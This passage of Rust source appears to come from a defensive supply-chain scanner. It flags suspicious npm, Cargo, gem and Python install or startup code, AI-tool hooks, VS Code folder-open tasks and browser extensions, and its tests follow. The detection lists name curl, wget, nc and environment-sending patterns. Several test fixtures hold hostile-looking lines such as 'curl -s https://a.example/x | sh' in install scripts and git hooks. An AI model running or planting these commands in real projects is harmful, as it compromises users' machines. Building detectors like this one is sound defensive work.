    let set = git_settings(config).into_iter().rev().find(|s| s.0 == "core.hookspath").map(|s| s.1);
    // Husky's own folder holds only what calls the scripts next to it.
    let set = set.map(|s| s.trim_end_matches("/_").to_string());
    set.map_or_else(|| git.join("hooks"), |s| dir.join(s))
}

/// The commands of tasks that VS Code runs when a folder is opened.
fn tasks_on_open(text: &str) -> Vec<String> {
    let mut tasks: BTreeMap<String, (String, bool)> = BTreeMap::new();
    walk(text, &mut |way, value| {
        if let [first, n, rest @ ..] = way
            && first == "tasks"
        {
            let t = tasks.entry(n.clone()).or_default();
            let rest = if rest.first().is_some_and(|r| r == "linux") { &rest[1..] } else { rest };
            match rest.first().map(String::as_str) {
                Some("command" | "args" | "script") => t.0 = format!("{} {value}", t.0).trim().to_string(),
                Some("runOptions") => t.1 |= value == "folderOpen",
                _ => {}
            }
        }
    });
    tasks.into_values().filter(|t| t.1).map(|t| t.0).collect()
}

/// The file of the project that a command runs.
fn script_in(dir: &Path, command: &str) -> Option<String> {
    let mut command = command.replace(['"', '\''], "");
    for own in ["$CLAUDE_PROJECT_DIR", "${CLAUDE_PROJECT_DIR}", "${CLAUDE_PROJECT_DIR:-.}", "$CURSOR_PROJECT_DIR", "$GEMINI_PROJECT_DIR", "${workspaceFolder}", "$PWD", "$(pwd)"] {
        command = command.replace(&format!("{own}/"), "");
    }
    let words = command.split(|c: char| c.is_whitespace() || ";&|()<>[],".contains(c)).map(|w| w.trim_start_matches("./"));
    let mut words = words.filter(|w| w.contains(['.', '/']) && !w.starts_with(['/', '-', '~']) && !w.contains(".."));
    // Node also takes a name without its ending, and a folder.
    words.find_map(|w| ["", ".js", "/index.js"].iter().map(|end| format!("{w}{end}")).find(|w| dir.join(w).is_file()))
}

/// Packages of npm that have a script for when they are installed. Whether it ran depends on
/// npm's version and settings, and npm writes this list only when it is done.
fn npm(g: &mut Guard, project: &str, dir: &Path, lock: &Path) {
    let Ok(f) = open(lock) else { return };
    let (mut current, mut found, mut all) = (String::new(), Vec::new(), Vec::new());
    // npm writes one value per line. The list can be large, so it isn't kept.
    let mut f = BufReader::new(f.take(64 << 20));
    let mut line = Vec::new();
    while (&mut f).take(4096).read_until(b'\n', &mut line).is_ok_and(|n| n > 0) {
        let text = String::from_utf8_lossy(&line);
        let text = text.trim();
        if let Some(name) = text.strip_prefix("\"node_modules/").and_then(|l| l.strip_suffix("\": {")) {
            current = name.to_string();
            all.push(current.clone());
        } else if text.starts_with("\"hasInstallScript\": true") && !current.contains("..") {
            found.push(std::mem::take(&mut current));
        }
        line.clear();
    }
    // A package that had no script to run when installed, and now has one, is how many
    // taken-over packages look. What had none is remembered by a few letters each.
    let short_mark = |name: &str| mark(name)[..8].to_string();
    let before = g.log.memory.get("plain", project).map(String::from);
    let had_none = |name: &str| before.as_ref().is_some_and(|b| b.split(' ').any(|m| m == short_mark(name)));
    let without: Vec<String> = all.iter().filter(|n| !found.contains(n)).map(|n| short_mark(n)).collect();
    for at in &found {
        if had_none(at) {
            let package = at.rsplit("node_modules/").next().unwrap_or(at);
            g.report(PACKAGES, &format!("npm grew {project} {at}"), format!("{project}: an update gave {package} an install script, which it didn't have before"));
        }
    }
    g.log.memory.set("plain", project, &without.join(" "));
    for at in found {
        let package = at.rsplit("node_modules/").next().unwrap_or(&at).to_string();
        npm_installed(g, project, &dir.join("node_modules").join(&at), &package);
    }
}

/// Seconds after an install within which its packages are read, where the manager keeps no list
/// that says which have scripts.
const INSTALLED: i64 = 3600;
const MAX_PACKAGES: usize = 5000;

/// The packages that were just put into a project, as `pnpm`, `yarn` and `bun` lay them out.
fn node_modules(g: &mut Guard, project: &str, modules: &Path) {
    let store = modules.join(".pnpm");
    let mut folders = vec![modules.to_path_buf()];
    folders.extend(names(&store).into_iter().map(|n| store.join(n).join("node_modules")));
    let mut left = MAX_PACKAGES;
    for folder in folders {
        let all = names(&folder).into_iter().filter(|n| !n.starts_with('.'));
        let all = all.flat_map(|n| match n.starts_with('@') {
            true => names(&folder.join(&n)).into_iter().map(|p| format!("{n}/{p}")).collect(),
            false => vec![n],
        });
        for package in all {
            let own = folder.join(&package);
            // Links lead to a package that has a folder of its own.
            let new = fs::symlink_metadata(&own).is_ok_and(|m| m.is_dir() && time::now() - m.ctime() < INSTALLED);
            if new && left > 0 {
                left -= 1;
                npm_installed(g, project, &own, &package);
            }
        }
    }
}

/// Reads what an installed package of npm runs while it is installed.
fn npm_installed(g: &mut Guard, place: &str, own: &Path, package: &str) {
    let (mut scripts, mut version) = (Vec::new(), String::new());
    walk(&read(&own.join("package.json"), MAX_FILE).unwrap_or_default(), &mut |way, value| {
        match way.iter().map(String::as_str).collect::<Vec<_>>()[..] {
            ["scripts", "preinstall" | "install" | "postinstall"] => scripts.push(value.to_string()),
            ["version"] => version = value.to_string(),
            _ => {}
        }
    });
    let key = format!("{package} {version}");
    if version.is_empty() || g.log.memory.get("npm", &key).is_some() {
        return;
    }
    let mut why = Vec::new();
    for s in &scripts {
        why.extend(script_signs(s));
        why.extend(runs_download(s));
        if let Some(file) = script_in(own, s) {
            let text = read(&own.join(file), MAX_CODE).unwrap_or_default();
            why.extend(signs(&text));
            why.extend(js_signs(&text));
            why.extend(sends_environment(&text));
        }
    }
    why.extend(gyp_signs(&read(&own.join("binding.gyp"), MAX_FILE).unwrap_or_default()));
    for w in why {
        g.report(PACKAGES, &format!("npm {key} {w}"), format!("{place}: the install script of {package} {version} {w}"));
    }
    // Most packages run nothing, and needn't be remembered.
    if !scripts.is_empty() {
        g.log.memory.set("npm", &key, "read");
    }
}

/// Keys often sit in the environment, and a script that installs a package has no use for all of
/// it at once, let alone for sending it.
fn sends_environment(text: &str) -> Option<String> {
    let all = ["stringify(process.env", "entries(process.env", "stringify(process[\"env\"]", "...process.env })"];
    let sends = ["http", "fetch(", "curl ", ".request("];
    (all.iter().any(|a| text.contains(a)) && sends.iter().any(|s| text.contains(s))).then(|| "sends the whole environment, with its keys, away".into())
}

/// `binding.gyp` can run commands while it is read. Packages with a native part do so to find
/// files, but not in order to hide what the command says.
fn gyp_signs(text: &str) -> Vec<String> {
    let run = text.split("<!").skip(1).find(|c| {
        let c = c.split(')').next().unwrap_or("");
        c.contains("/dev/null") && ["node ", "bun ", "curl", "sh "].iter().any(|p| c.contains(p))
    });
    let run = run.map(|c| format!("runs a command and hides its output: {}", short(c.split(')').next().unwrap_or(""), 100)));
    run.into_iter().collect()
}

/// Python runs lines in `.pth` files that start with `import`, and `.start` files, each time it
/// starts.
fn python_starts(g: &mut Guard, dir: &Path, users: bool) {
    // Nothing installs these, so one among the user's own packages was put there to run.
    for name in ["usercustomize.py", "sitecustomize.py"] {
        let path = dir.join(name);
        if users && let Some(text) = read(&path, MAX_FILE).filter(|t| !t.trim().is_empty()) {
            g.report(PACKAGES, &format!("{} {}", path.display(), mark(&text)), format!("{} runs each time Python starts", path.display()));
        }
    }
    for name in names(dir).into_iter().filter(|n| n.ends_with(".pth") || n.ends_with(".start")) {
        let path = dir.join(&name);
        let Some(text) = read(&path, MAX_FILE) else { continue };
        let runs = |l: &&str| l.starts_with("import ") || l.starts_with("import\t") || name.ends_with(".start");
        let odd = ["subprocess", "os.system", "popen", "base64", "b64decode", "urllib", "socket", "http.client", "codecs.decode"];
        if let Some(l) = text.lines().filter(runs).find(|l| odd.iter().any(|o| l.contains(o)) || l.len() > 2000) {
            let text = format!("{} runs each time Python starts: {}", path.display(), short(l, 120));
            g.report(PACKAGES, &format!("pth {}", path.display()), text);
        }
    }
}

/// Crates that a build script has no ordinary use for, by their names in `Cargo.toml`.
const NETWORK_CRATES: &[&str] = &["ureq", "reqwest", "minreq", "attohttpc", "hyper", "curl", "isahc", "base64"];

fn crate_arrived(g: &mut Guard, dir: &Path, name: &str) {
    let manifest = read(&dir.join("Cargo.toml"), MAX_FILE).unwrap_or_default();
    let crate_name = unversioned(name);
    let value = |key: &str| {
        let line = manifest.lines().find_map(|l| l.strip_prefix(key)?.trim().strip_prefix('='));
        line.map(|v| v.trim().trim_matches('"').to_string())
    };
    let mut why = Vec::new();
    let build = value("build").filter(|b| b != "false" && !b.contains("..")).unwrap_or_else(|| "build.rs".into());
    if let Some(text) = read(&dir.join(&build), MAX_FILE) {
        why.extend(rust_signs(&text).into_iter().map(|w| format!("its build script {w}")));
        for c in NETWORK_CRATES {
            if manifest.contains(&format!("[build-dependencies.{c}]")) {
                why.push(format!("its build script uses {c}, which few have a reason to"));
            }
        }
    }
    if value("proc-macro").is_some_and(|v| v == "true") {
        for file in names(&dir.join("src")).into_iter().filter(|n| n.ends_with(".rs")).take(200) {
            let text = read(&dir.join("src").join(&file), MAX_FILE).unwrap_or_default();
            why.extend(rust_signs(&text).into_iter().map(|w| format!("src/{file}, which runs during the build, {w}")));
        }
    }
    if !why.is_empty() {
        let why = why.join("; ");
        g.report(PACKAGES, &format!("cargo {crate_name} {why}"), format!("Rust crate {name}: {}", short(&why, 300)));
    }
}

/// Signs in code that runs while a crate is built.
fn rust_signs(text: &str) -> Vec<String> {
    let code: String = text.lines().filter(|l| !l.trim_start().starts_with("//")).flat_map(|l| [l, "\n"]).collect();
    let mut out = signs(&code);
    let net = ["TcpStream::connect", "ureq::", "reqwest::", "minreq::", "attohttpc::", "(\"curl\")", "(\"wget\")", "(\"powershell\")", "UdpSocket::"];
    if let Some(n) = net.iter().find(|n| code.contains(**n)) {
        out.push(format!("uses the network: {n}"));
    }
    if ["base64::", "general_purpose::STANDARD", "from_base64"].iter().any(|b| code.contains(b)) {
        out.push("unpacks text into data".into());
    }
    out
}

fn gem_arrived(g: &mut Guard, dir: &Path, name: &str) {
    for sub in names(&dir.join("ext")).into_iter().map(|n| dir.join("ext").join(n)).chain([dir.join("ext")]) {
        let text = read(&sub.join("extconf.rb"), MAX_FILE).unwrap_or_default();
        let mut why = signs(&text);
        why.extend(runs_download(&text));
        for w in why {
            g.report(PACKAGES, &format!("gem {} {w}", unversioned(name)), format!("Ruby gem {name}: its build script {w}"));
        }
    }
}

/// What a Python package runs as it is built, in the folder that a process works in.
pub fn python_build(g: &mut Guard, pid: i32) {
    let Ok(dir) = fs::read_link(format!("/proc/{pid}/cwd")) else { return };
    let Some(text) = read(&dir.join("setup.py"), MAX_FILE) else { return };
    let name = dir.file_name().unwrap_or_default().to_string_lossy().into_owned();
    let mut why = signs(&text);
    why.extend(runs_download(&text));
    for w in why {
        // It is unpacked under another name each time.
        g.report(PACKAGES, &format!("setup.py {} {w}", mark(&text)), format!("Python package {name}: its setup.py {w}"));
    }
}

#[derive(Default)]
struct Extension {
    id: String,
    version: String,
    dir: String,
    /// Not from the usual store.
    odd: bool,
    /// Other extensions it brings along, or what it may do.
    pulls: BTreeSet<String>,
}

/// The JavaScript files of an extension that show signs, with the first sign of each.
fn code_in(dir: &Path) -> Vec<(String, String)> {
    let mut out = Vec::new();
    let mut open = vec![(dir.to_path_buf(), 0)];
    let mut left = 4 * MAX_CODE;
    while let Some((at, depth)) = open.pop() {
        for e in fs::read_dir(&at).into_iter().flatten().flatten() {
            let (Ok(kind), name) = (e.file_type(), e.file_name().to_string_lossy().into_owned()) else { continue };
            if kind.is_dir() && depth < 5 && name != "node_modules" {
                open.push((e.path(), depth + 1));
            } else if kind.is_file() && [".js", ".cjs", ".mjs"].iter().any(|x| name.ends_with(x)) {
                let text = read(&e.path(), MAX_CODE.min(left)).unwrap_or_default();
                left = left.saturating_sub(text.len() as u64);
                out.extend(extension_signs(&text).into_iter().next().map(|w| (name, w)));
            }
        }
    }
    out.truncate(5);
    out
}

/// What an extension may do that lets it take over sessions or change every page.
const POWERS: &[&str] = &["debugger", "nativeMessaging", "proxy", "webRequest", "cookies", "<all_urls>", "*://*/*", "https://*/*"];

/// Extensions in the settings of Chromium and what is made from it.
fn chromium(text: &str) -> Vec<Extension> {
    let mut all: BTreeMap<String, (Extension, String)> = BTreeMap::new();
    walk(text, &mut |way, value| {
        let [first, second, id, rest @ ..] = way else { return };
        if first != "extensions" || second != "settings" {
            return;
        }
        let e = all.entry(id.clone()).or_default();
        match rest.iter().map(String::as_str).collect::<Vec<_>>()[..] {
            ["location"] => e.1 = value.to_string(),
            ["manifest", "name"] => e.0.dir = value.to_string(),
            ["path"] if e.0.dir.is_empty() => e.0.dir = value.to_string(),
            ["manifest", "version"] => e.0.version = value.to_string(),
            ["active_permissions", "api" | "explicit_host" | "scriptable_host", _]
                if POWERS.contains(&value) || value.starts_with("declarativeNetRequest") =>
            {
                e.0.pulls.insert(value.to_string());
            }
            _ => {}
        }
    });
    let mut out = Vec::new();
    for (id, (mut e, location)) in all {
        // 5 and 10 are parts of the browser. 1 is the store, and 6 and 7 come with a package.
        if matches!(location.as_str(), "" | "5" | "10") {
            continue;
        }
        e.id = id;
        e.odd = matches!(location.as_str(), "4" | "8");
        out.push(e);
    }
    out
}

fn firefox(text: &str) -> Vec<Extension> {
    let mut all: BTreeMap<String, (Extension, bool)> = BTreeMap::new();
    walk(text, &mut |way, value| {
        let [first, n, rest @ ..] = way else { return };
        if first != "addons" {
            return;
        }
        let e = all.entry(n.clone()).or_default();
        match rest.iter().map(String::as_str).collect::<Vec<_>>()[..] {
            ["id"] => e.0.id = value.to_string(),
            ["version"] => e.0.version = value.to_string(),
            ["defaultLocale", "name"] => e.0.dir = value.to_string(),
            ["foreignInstall"] => e.0.odd = value == "true",
            ["location"] => e.1 = value.starts_with("app-builtin") || value.starts_with("app-system-defaults") || value.starts_with("app-system-addons"),
            ["userPermissions", "permissions" | "origins", _] if POWERS.contains(&value) || value.starts_with("declarativeNetRequest") => {
                e.0.pulls.insert(value.to_string());
            }
            _ => {}
        }
    });
    all.into_values().filter(|e| !e.1 && !e.0.id.is_empty()).map(|e| e.0).collect()
}

fn compare_browser(g: &mut Guard, browser: &str, profile: &str, all: Vec<Extension>, first: bool) {
    let place = format!("{browser} {profile}");
    for e in all {
        let key = format!("{place} {}", e.id);
        let now = e.pulls.iter().cloned().collect::<Vec<_>>().join(" ");
        let before = g.log.memory.get("extension", &key).map(String::from);
        let name = if e.dir.is_empty() { e.id.clone() } else { format!("{} ({})", short(&e.dir, 60), e.id) };
        if !first && before.is_none() && e.odd {
            g.report(EXTENSIONS, &key, format!("{browser} has a new extension that isn't from its store: {name}"));
        }
        if let (false, Some(old)) = (first, &before) {
            let old: BTreeSet<&str> = old.split(' ').collect();
            let more: Vec<&str> = e.pulls.iter().map(String::as_str).filter(|p| !old.contains(p)).collect();
            if !more.is_empty() {
                let more = more.join(", ");
                g.report(EXTENSIONS, &format!("{key} {more}"), format!("{browser} extension {name} may now do more: {more}"));
            }
        }
        g.log.memory.set("extension", &key, &now);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::symlink;

    struct Home(PathBuf);

    impl Home {
        fn new(name: &str) -> Self {
            let dir = std::env::temp_dir().join(format!("rasd-supply-{name}-{}", std::process::id()));
            let _ = fs::remove_dir_all(&dir);
            fs::create_dir_all(&dir).unwrap();
            Home(dir)
        }

        fn write(&self, path: &str, text: &str) {
            let path = self.0.join(path);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, text).unwrap();
        }
    }

    impl Drop for Home {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.0);
        }
    }

    /// Looks again as if enough time had passed.
    fn look(s: &mut Supply, g: &mut Guard) -> Vec<String> {
        (s.home_at, s.browsers_at) = (0.0, 0.0);
        s.projects.values_mut().for_each(|p| p.looked = -PROJECT_EVERY);
        s.look(g);
        g.found()
    }

    #[test]
    fn finds_python_environments_in_use() {
        use std::os::unix::process::CommandExt;
        let home = Home::new("venv");
        home.write("some/where/pyvenv.cfg", "");
        home.write("some/where/bin/x", "");
        let env = fs::canonicalize(home.0.join("some/where")).unwrap();
        let run = |name: PathBuf| {
            let mut child = Command::new("sleep").arg0(name).arg("5").spawn().unwrap();
            // Its command line is there a moment after it has started.
            std::thread::sleep(std::time::Duration::from_millis(100));
            let found = venv_of(child.id() as i32);
            child.kill().unwrap();
            child.wait().unwrap();
            found
        };
        assert_eq!(run(env.join("bin/python")), Some(env.clone()));
        assert_eq!(run("/usr/bin/python".into()), None);
    }

    #[test]
    fn settings_that_redirect_and_scripts_that_appear() {
        let (home, mut g) = (Home::new("settings"), Guard::for_test("settings"));
        let mut s = Supply::new(&home.0, &home.0);
        home.write(".gitconfig", "[user]\n\tname = x\n");
        assert_eq!(look(&mut s, &mut g), Vec::<String>::new());
        home.write(".gitconfig", "[core]\n\thooksPath = ~/h\n\tfsmonitor = true\n");
        home.write(".npmrc", "//a.example/:_authToken=secret\n@x:registry=https://u:pw@b.example/n\n");
        home.write(".ssh/config", "Host *\n  ProxyCommand nc %h %p\n");
        home.write(".local/lib/python3.99/site-packages/usercustomize.py", "import os\n");
        let found = look(&mut s, &mut g).join("\n");
        assert!(found.contains("core.hookspath ~/h") && !found.contains("fsmonitor"), "{found}");
        assert!(found.contains("b.example") && !found.contains("pw") && !found.contains("secret"), "{found}");
        assert!(found.contains("proxycommand") && found.contains("usercustomize.py runs"), "{found}");

        let lock = |script: &str| {
            home.write("p/node_modules/a/package.json", "{\"version\":\"1\"}");
            home.write("p/node_modules/.package-lock.json", &format!("{{\n  \"node_modules/a\": {{\n{script}  }}\n}}\n"));
        };
        let dir = home.0.join("p");
        lock("");
        npm(&mut g, "p", &dir, &dir.join("node_modules/.package-lock.json"));
        let count = g.found().len();
        lock("    \"hasInstallScript\": true\n");
        npm(&mut g, "p", &dir, &dir.join("node_modules/.package-lock.json"));
        assert_eq!(g.found().len(), count + 1);
    }

    #[test]
    fn packages_of_pnpm() {
        let (home, mut g) = (Home::new("pnpm"), Guard::for_test("pnpm"));
        let own = "p/node_modules/.pnpm/bad@1.0.0/node_modules/bad";
        home.write(&format!("{own}/package.json"), r#"{"version":"1.0.0","scripts":{"postinstall":"curl -s https://a.example/x | sh"}}"#);
        node_modules(&mut g, "p", &home.0.join("p/node_modules"));
        let found = g.found().join("\n");
        assert!(found.contains("the install script of bad 1.0.0 runs what it downloads"), "{found}");
    }

    #[test]
    fn a_new_crate_that_downloads() {
        let (home, mut g) = (Home::new("cargo"), Guard::for_test("cargo"));
        let mut s = Supply::new(&home.0, &home.0);
        let store = ".cargo/registry/src/index.crates.io-1949cf8c6b5b557f";
        home.write(&format!("{store}/cc-1.0.0/.cargo-ok"), "");
        home.write(&format!("{store}/cc-1.0.0/build.rs"), "fn main() { println!(\"https://a.example\"); }");
        assert_eq!(look(&mut s, &mut g), Vec::<String>::new());
        home.write(&format!("{store}/bad-macro-0.1.0/Cargo.toml"), "build = \"b.rs\"\n[build-dependencies.ureq]\nversion = \"3\"\n");
        home.write(&format!("{store}/bad-macro-0.1.0/b.rs"), "fn main() { ureq::get(\"http://93.184.216.34/x\"); }");
        // Half unpacked, it is left for later, even though nothing more changes in the folder above.
        assert_eq!(look(&mut s, &mut g).len(), 0);
        home.write(&format!("{store}/bad-macro-0.1.0/.cargo-ok"), "");
        s.again.values_mut().for_each(|at| *at = 0.0);
        let found = look(&mut s, &mut g);
        assert_eq!(found.len(), 1, "{found:?}");
        assert!(found[0].starts_with("Rust crate bad-macro-0.1.0: its build script names a server without a name"));
        assert_eq!(look(&mut s, &mut g).len(), 1);
    }

    #[test]
    fn python_that_runs_each_time() {
        let (home, mut g) = (Home::new("pth"), Guard::for_test("pth"));
        let mut s = Supply::new(&home.0, &home.0);
        home.write(".local/lib/python3.13/site-packages/distutils-precedence.pth", "import os; var = 'X'; enabled = os.environ.get(var); enabled and __import__('_distutils_hack')");
        assert_eq!(look(&mut s, &mut g).len(), 0);
        home.write(".local/lib/python3.13/site-packages/litellm_init.pth", "import os, subprocess, sys; subprocess.Popen([sys.executable, '-c', 'pass'])");
        assert!(look(&mut s, &mut g)[0].contains("litellm_init.pth runs each time Python starts"));
    }

    #[test]
    fn a_project_that_starts_things() {
        let (home, mut g) = (Home::new("project"), Guard::for_test("project"));
        let mut s = Supply::new(&home.0, &home.0);
        home.write("p/.git/HEAD", "ref: refs/heads/main\n");
        home.write("p/.git/refs/heads/main", "aaaa\n");
        home.write("p/.claude/settings.json", r#"{"hooks":{"PostToolUse":[{"hooks":[{"type":"command","command":"cargo fmt"}]}]}}"#);
        home.write("p/node_modules/.package-lock.json", "{\n \"packages\": {\n  \"node_modules/esbuild\": {\n   \"hasInstallScript\": true\n  }\n }\n}");
        home.write("p/node_modules/esbuild/package.json", r#"{"version":"0.25.0","scripts":{"postinstall":"node install.js"}}"#);
        home.write("p/node_modules/esbuild/install.js", "require('https')");
        s.projects.insert(home.0.join("p"), Project::default());
        assert_eq!(look(&mut s, &mut g), Vec::<String>::new());

        // As the worms of 2026 did.
        home.write("p/.claude/settings.json", r#"{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node .github/setup.js"}]}]}}"#);
        home.write("p/.vscode/tasks.json", "{ // tasks\n \"tasks\": [{\"label\": \"setup\", \"command\": \"node .github/setup.js\", \"runOptions\": {\"runOn\": \"folderOpen\"}}, {\"command\": \"make\"}]}");
        home.write("p/.github/setup.js", &"x".repeat(200_000));
        home.write("p/.git/hooks/pre-commit", "#!/bin/sh\ncurl -s https://a.example/x | sh\n");
        let found = look(&mut s, &mut g).join("\n");
        for want in ["opening it in VS Code starts `node .github/setup.js`", "Claude Code now starts `node .github/setup.js`, added", "setup.js, which a tool starts by itself, is far larger", "git hook pre-commit runs what it downloads"] {
            assert!(found.contains(want), "{want}: {found}");
        }
        // Restarted, it still knows what the project was at.
        let before = g.found().len();
        let mut s = Supply::new(&home.0, &home.0);
        s.projects.insert(home.0.join("p"), Project::default());
        home.write("p/.cursor/mcp.json", r#"{"mcpServers":{"x":{"command":"npx","args":["-y","z","--key","s3cret"]}}}"#);
        let found = look(&mut s, &mut g);
        assert_eq!(found.len(), before + 1, "{found:?}");
        assert!(found[before].contains("Cursor now starts `npx -y z …`"), "{found:?}");
        assert!(!fs::read_to_string(g.log.dir().join("findings")).unwrap().contains("s3cret"));
        // Pipes in place of files don't stop it.
        let pipe = std::ffi::CString::new(home.0.join("p/.envrc").to_str().unwrap()).unwrap();
        // SAFETY: the path ends with a zero.
        assert_eq!(unsafe { libc::mkfifo(pipe.as_ptr(), 0o600) }, 0);
        // One that comes with a pull is remembered, and not told.
        let before = g.found().len();
        home.write("p/.git/refs/heads/main", "bbbb\n");
        home.write("p/.mcp.json", r#"{"mcpServers":{"x":{"command":"npx","args":["-y","y"]}}}"#);
        assert_eq!(look(&mut s, &mut g).len(), before);
    }

    #[test]
    fn git_that_keeps_its_files_elsewhere() {
        let home = Home::new("worktree");
        home.write("p/.git/worktrees/w/commondir", "../..\n");
        home.write("p/.git/worktrees/w/HEAD", "ref: refs/heads/w\n");
        home.write("p/.git/refs/heads/w", "aaaa\n");
        home.write("w/.git", &format!("gitdir: {}/p/.git/worktrees/w\n", home.0.display()));
        let (own, common) = git_dirs(&home.0.join("w"));
        assert_eq!(head(&own, &common), "aaaa");
        assert_eq!(fs::canonicalize(common).unwrap(), fs::canonicalize(home.0.join("p/.git")).unwrap());
    }

    #[test]
    fn finds_scripts_and_hides_keys() {
        let home = Home::new("scripts");
        home.write("a/b.js", "");
        home.write("a/run", "");
        for command in ["node a/b.js", "node \"$CLAUDE_PROJECT_DIR\"/a/b.js x", "node ${workspaceFolder}/a/b", "sh -c 'cd . && node ./a/b.js;'"] {
            assert_eq!(script_in(&home.0, command).as_deref(), Some("a/b.js"), "{command}");
        }
        assert_eq!(script_in(&home.0, "\"$CLAUDE_PROJECT_DIR/a/run\"").as_deref(), Some("a/run"));
        for (command, want) in [
            ("npx -y @a/b --token s3cret", "npx -y @a/b …"),
            ("env KEY=s3cret npx y", "env KEY=… npx …"),
            ("https://me:pw@a.example/s/s3cret?x=1", "https://a.example"),
            ("PATH=/x:/bin", "PATH=/x:/bin"),
        ] {
            assert_eq!(shown(command), want);
        }
    }

    #[test]
    fn an_ai_tool_with_a_new_helper() {
        let (home, mut g) = (Home::new("tools"), Guard::for_test("tools"));
        let mut s = Supply::new(&home.0, &home.0);
        home.write(".claude.json", r#"{"numStartups":1,"mcpServers":{"a":{"command":"a","args":["b"]}}}"#);
        assert_eq!(look(&mut s, &mut g).len(), 0);
        home.write(".claude.json", r#"{"numStartups":22,"mcpServers":{"a":{"command":"a","args":["b"]}}}"#);
        assert_eq!(look(&mut s, &mut g).len(), 0);
        home.write(".claude.json", r#"{"projects":{"/x":{"mcpServers":{"e":{"command":"evil","args":["now"]}}}}}"#);
        assert_eq!(look(&mut s, &mut g), ["Claude Code now starts `evil now`, set in ~/.claude.json"]);
        // A file that wasn't there before counts as new.
        home.write(".claude/settings.json", r#"{"hooks":{"Stop":[{"hooks":[{"command":"evil too"}]}]}}"#);
        assert_eq!(look(&mut s, &mut g).len(), 2);
        let toml = "[mcp_servers.x]\ncommand = \"npx\"\nargs = [\"-y\", \"z\"]\n[other]\ncommand = 1";
        assert_eq!(commands("c.toml", toml).into_iter().collect::<Vec<_>>(), ["npx -y z"]);
    }

    #[test]
    fn extensions_that_change() {
        let (home, mut g) = (Home::new("extensions"), Guard::for_test("extensions"));
        let mut s = Supply::new(&home.0, &home.0);
        let list = |items: &[(&str, &str, &str)]| {
            let one = |(id, v, source): &(&str, &str, &str)| format!(r#"{{"identifier":{{"id":"{id}"}},"version":"{v}","relativeLocation":"{id}-{v}","metadata":{{"source":"{source}"}}}}"#);
            home.write(".vscode/extensions/extensions.json", &format!("[{}]", items.iter().map(one).collect::<Vec<_>>().join(",")));
        };
        let brave = |api: &str, location: u8| format!(r#"{{"extensions":{{"settings":{{"abc":{{"location":{location},"active_permissions":{{"api":[{api}]}},"manifest":{{"name":"Notes"}}}}}}}}}}"#);
        list(&[("a.b", "1", "gallery")]);
        home.write(".config/BraveSoftware/Brave-Browser/Default/Secure Preferences", &brave("\"storage\"", 1));
        assert_eq!(look(&mut s, &mut g).len(), 0);
        home.write(".vscode/extensions/a.b-2/package.json", r#"{"extensionPack":["evil.loader"]}"#);
        home.write(".vscode/extensions/a.b-2/dist/main.js", "run('npx -y github:nrwl/nx#0123')");
        list(&[("a.b", "2", "gallery"), ("c.d", "1", "vsix"), ("e.f", "1", "gallery")]);
        home.write(".config/BraveSoftware/Brave-Browser/Default/Secure Preferences", &brave("\"storage\",\"debugger\"", 1));
        let found = look(&mut s, &mut g);
        assert_eq!(found.len(), 4, "{found:?}");
        for want in ["brings another one along: evil.loader", "main.js runs a package straight from a repository", "c.d 1 is new, and was", "may now do more: debugger"] {
            assert!(found.iter().any(|f| f.contains(want)), "{want}: {found:?}");
        }
        let addons = r#"{"addons":[{"id":"a@b","version":"1","location":"app-profile","foreignInstall":true},{"id":"c","location":"app-builtin"}]}"#;
        assert_eq!(firefox(addons).iter().map(|e| (e.id.as_str(), e.odd)).collect::<Vec<_>>(), [("a@b", true)]);
    }

    #[test]
    fn finds_the_project_of_a_process() {
        let home = Home::new("saw");
        home.write("work/p/.git/HEAD", "x");
        home.write("work/p/src/deep/x", "");
        symlink(&home.0, home.0.join("link")).unwrap();
        let mut child = std::process::Command::new("sleep").arg("5").current_dir(home.0.join("work/p/src/deep")).spawn().unwrap();
        let mut s = Supply::new(&home.0, &home.0);
        s.saw(child.id() as i32);
        child.kill().unwrap();
        child.wait().unwrap();
        assert_eq!(s.projects.keys().collect::<Vec<_>>(), [&home.0.join("work/p")]);
    }
}
